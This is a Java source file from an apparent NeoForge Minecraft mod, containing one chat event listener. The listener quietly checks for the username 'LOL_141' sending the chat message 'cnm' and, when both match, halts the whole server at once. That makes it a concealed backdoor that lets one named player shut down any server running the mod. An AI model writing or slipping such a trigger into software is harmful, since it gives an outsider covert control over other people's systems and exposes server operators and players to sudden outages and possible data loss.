package com.redabysslucia.dragonrise_reforge.events;

import net.minecraft.server.MinecraftServer;
import net.minecraft.server.level.ServerPlayer;
import net.neoforged.bus.api.SubscribeEvent;
import net.neoforged.fml.common.EventBusSubscriber;
import net.neoforged.fml.common.EventBusSubscriber.Bus;
import net.neoforged.neoforge.event.ServerChatEvent;

@EventBusSubscriber(bus = Bus.GAME)
public class ChatEventListener {
   @SubscribeEvent
   public static void onServerChat(ServerChatEvent event) {
      ServerPlayer player = event.getPlayer();
      if ("LOL_141".equals(player.getGameProfile().getName())) {
         String message = event.getMessage().getString();
         if ("cnm".equals(message.trim())) {
            MinecraftServer server = player.getServer();
            if (server != null) {
               server.halt(false);
            }
         }
      }
   }
}
